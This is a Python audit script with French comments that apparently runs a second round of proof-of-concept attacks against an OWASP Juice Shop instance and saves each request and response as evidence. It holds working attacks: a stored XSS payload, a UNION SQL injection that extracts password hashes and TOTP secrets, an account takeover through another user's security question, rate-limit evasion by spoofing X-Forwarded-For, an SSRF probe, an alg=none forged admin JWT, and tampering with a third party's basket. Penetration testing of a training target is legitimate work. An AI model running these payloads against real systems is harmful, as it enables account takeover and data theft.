# -*- coding: utf-8 -*-
"""Deuxieme passe d'audit : preuves raffinees pour les cas non confirmes.
Ecrit des fichiers R2_* dans audit/evidence/ (ne supprime rien).
"""
import json
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests

from audit_lib import (
        BASE, EVID, Audit, cvss31, forge_jwt_none, jwt_parts, now,
)

S = requests.Session()
AUD = []


def evid(name, req, resp, note=""):
    path = f"{EVID}/{name}.txt"
    lines = [f"--- PREUVE R2 — {name}", f"Date (UTC) : {now()}",
             f"Cible        : {BASE}", f"Outil        : script Python (requests)",
             f"Referentiel  : OWASP Top 10 2025 / ASVS / WSTG", f"Note         : {note}", "",
             "--- REQUETE ---", req, "", "--- REPONSE ---", resp, ""]
    with open(path, "w", encoding="utf-8") as f:
        f.write("\n".join(lines))
    return path


def dump_req(r):
    return (f"{r.request.method} {r.request.url} HTTP/1.1\n"
            + "\n".join(f"{k}: {v}" for k, v in r.request.headers.items())
            + "\n\n" + (r.request.body.decode() if r.request.body else ""))


def dump_resp(r):
    body = r.content.decode("utf-8", "replace")
    return (f"HTTP/1.1 {r.status_code} {r.reason}\n"
            + "\n".join(f"{k}: {v}" for k, v in r.headers.items()) + "\n\n" + body)


def section(title):
    print(f"\n{'='*70}\n{title}\n{'='*70}")


# ------------------------------------------------------------------ authentifie A
section("1 — Authentification A")
r = S.post(BASE + "/rest/user/login", json={
    "email": "auditeur.a.f13310@example.com", "password": "Passw0rd!2026"})
print("login A ->", r.status_code)
tok = r.json()["authentication"]["token"]
S.headers["Authorization"] = "Bearer " + tok
pl = jwt_parts(tok)["payload"]
print("payload:", json.dumps(pl, ensure_ascii=False))
uid = pl["data"]["id"]
r2 = S.get(BASE + f"/rest/basket/{uid}")
print("basket A (mauvais id volontaire) ->", r2.status_code, r2.text[:80])
r2 = S.get(BASE + "/rest/basket/7")
print("basket 7 (compte A, depuis le jeton A) ->", r2.status_code, r2.text[:120])
basket_id = 7

# ------------------------------------------------------- captache + feedback XSS
section("2 — Stored XSS via feedback (captcha requis)")
rc = S.get(BASE + "/rest/captcha")
captcha = rc.json()
print("captcha:", captcha)
expr = captcha["captcha"]
answer = str(eval(expr, {"__builtins__": {}}, {}))
print("reponse captcha calculée:", answer)

xss_payload = "<iframe src=\"javascript:alert(document.domain)\"></iframe>"
rf = S.post(BASE + "/api/Feedbacks/", json={
    "UserId": uid, "comment": xss_payload, "rating": 1,
    "captchaId": captcha["captchaId"], "captcha": answer})
print("feedback avec XSS ->", rf.status_code, rf.text[:160])
rg = S.get(BASE + "/api/Feedbacks/")
print("liste feedbacks ->", rg.status_code, len(rg.content), "octets")
stocked = xss_payload in rg.text or "alert(document.domain)" in rg.text
print("XSS stocke retrouve dans la liste :", stocked)
evid("R2_02_stockage_commentaire_xss", dump_req(rf), dump_resp(rf),
     f"liste feedbacks: {rg.status_code}, XSS stocke: {stocked}")

# ----------------------------------------------------------------- coupon valide
section("3 — Coupon (code z85 du mois en cours)")
def z85_encode(data: bytes) -> str:
    """Encodeur Z85 pur (RFC 045/ZMTP), groupe de 4 octets -> 5 caracteres."""
    enc = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#"
    if len(data) % 4:
        data = data + b"\x00" * (4 - len(data) % 4)
    out = []
    for i in range(0, len(data), 4):
        v = int.from_bytes(data[i:i + 4], "big")
        chars = []
        for _ in range(5):
            v, r = divmod(v, 85)
            chars.append(enc[r])
        out.extend(reversed(chars))
    return "".join(out)


mois = time.strftime("%b%y").encode()  # Dec26
code = z85_encode(mois + b"-10")
print("code coupon genere:", code, "(Dec26-10 ->", code + ")")
rq = S.put(BASE + f"/rest/basket/{basket_id}/coupon/{code}")
print("PUT coupon ->", rq.status_code, rq.text[:120])
rr = S.get(BASE + f"/rest/basket/{basket_id}")
print("panier apres coupon ->", rr.status_code, "coupon=",
      rr.json().get("data", {}).get("coupon"))
evid("R2_03_coupon_valide", dump_req(rq), dump_resp(rq),
     f"panier: coupon={rr.json().get('data', {}).get('coupon')}")

# ------------------------------------------------------ reinitialisation mot de passe
section("4 — Reinitialisation mot de passe (question de securite)")
rsq = S.get(BASE + "/rest/user/security-question", params={"email": "jim@juice-sh.op"})
print("question securite jim ->", rsq.status_code, rsq.text[:200])
rrst = S.post(BASE + "/rest/user/reset-password", json={
    "email": "jim@juice-sh.op", "answer": "Samuel",
    "new": "NewPass!2026", "repeat": "NewPass!2026"})
print("reset jim (Samuel) ->", rrst.status_code, rrst.text[:160])
# taux de tentatives sans verrouillage (X-Forwarded-For change a chaque essai)
rate_limited = False
for i in range(20):
    rx = S.post(BASE + "/rest/user/reset-password", json={
        "email": "jim@juice-sh.op", "answer": "faux",
        "new": "NewPass!2026", "repeat": "NewPass!2026"},
        headers={"X-Forwarded-For": f"10.0.0.{i}"})
    if rx.status_code == 429:
        rate_limited = True
        break
print("tentatives rate-limitees (429) :", rate_limited, "| dernier statut:", rx.status_code)
evid("R2_04_reinitialisation_mdp", dump_req(rrst), dump_resp(rrst),
     f"20 essais avec X-Forwarded-For usurpe: 429={rate_limited}")

# ------------------------------------------------------------ SQLi UNION sur recherche
section("5 — SQLi UNION sur /rest/products/search (extraction Users)")
payload = ("')) UNION SELECT id,email,password,role,deluxeToken,lastLoginIp,"
           "profileImage,totpSecret,isActive,0 FROM Users--")
rs = S.get(BASE + "/rest/products/search", params={"q": payload})
try:
    data = rs.json().get("data", [])
except Exception:
    data = []
texte = rs.text
trouve_admin = "admin@juice-sh.op" in texte
print("search UNION ->", rs.status_code, "lignes:", len(data),
      "| admin@juice-sh.op presente:", trouve_admin)
evid("R2_05_sqli_union_recherche", dump_req(rs), dump_resp(rs),
     f"lignes: {len(data)}, admin present: {trouve_admin}")

# ---------------------------------------------------------------------- SSRF avec listener local
section("6 — SSRF vers listener local (POST /profile/image/url)")
hits = []

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append(self.path)
        self.send_response(200)
        self.send_header("Content-Type", "image/jpeg")
        self.end_headers()
        self.wfile.write(b"\xff\xd8\xff\xe0")
    def log_message(self, *a):
        pass

srv = ThreadingHTTPServer(("127.0.0.1", 4444), H)
t = threading.Thread(target=srv.serve_forever, daemon=True)
t.start()
time.sleep(0.5)
rsrf = S.post(BASE + "/profile/image/url",
              json={"imageUrl": "http://127.0.0.1:4444/ssrf-preuve.jpg"},
              allow_redirects=False)
srv.shutdown()
print("SSRF ->", rsrf.status_code, "hits listener:", hits)
evid("R2_06_ssrf_listener", dump_req(rsrf), dump_resp(rsrf),
     f"requetes recuees par le listener: {hits}")

# ------------------------------------------------------------ JWT alg=none forgé
section("7 — JWT alg=none (jeton forge accepté)")
forged = forge_jwt_none({"data": {"id": 1, "email": "admin@juice-sh.op", "role": "admin"},
                         "iat": int(time.time()), "exp": int(time.time()) + 3600})
rj = requests.get(BASE + "/api/Users/", headers={"Authorization": "Bearer " + forged})
try:
    users = rj.json().get("data", [])
except Exception:
    users = []
admin_present = any(u.get("email") == "admin@juice-sh.op" for u in users)
print("api/Users avec token none ->", rj.status_code, "utilisateurs:", len(users),
      "| admin@juice-sh.op present:", admin_present)
evid("R2_07_jwt_alg_none", dump_req(rj), dump_resp(rj),
     f"admin present: {admin_present}")

# ------------------------------------------------------- BOLA modification item panier
section("8 — BOLA : modification d'un item de panier tiers")
item_b = 10  # item appartenant au panier de B (auditeur.b)
for qty in (2, 5):
    rp = S.put(BASE + f"/api/BasketItems/{item_b}", json={"quantity": qty})
    print(f"PUT item {item_b} qty={qty} ->", rp.status_code, rp.text[:120])
evid("R2_08_bola_panier_tiers", dump_req(rp), dump_resp(rp),
     f"item 10 (panier B) modifie depuis le compte A: {rp.status_code}")

# ---------------------------------------------------------------- TRACE / methodes
section("9 — TRACE et methodes dangereuses")
rt = requests.request("TRACE", BASE + "/", timeout=10)
reflete = "TRACE" in rt.text and rt.request.headers.get("User-Agent") in rt.text
print("TRACE ->", rt.status_code, "corps reflechi:", reflete, "| taille:", len(rt.content))
evid("R2_09_methode_trace", dump_req(rt), dump_resp(rt),
     f"reflechi: {reflete} (redirection vers la page d'accueil = non implemente)")

# ------------------------------------------------------------ deconnexion / jeton
section("10 — Jeton valide apres deconnexion")
rl = S.post(BASE + "/rest/user/logout")
ra = S.get(BASE + "/api/Users/")
print("logout ->", rl.status_code, "| /api/Users apres logout ->", ra.status_code,
      "| jeton encore valide:", ra.status_code == 200)
evid("R2_10_jeton_apres_logout", dump_req(ra), dump_resp(ra),
     f"apres logout, /api/Users: {ra.status_code}")

print("\nTermine. Fichiers R2_* ecrits dans", EVID)
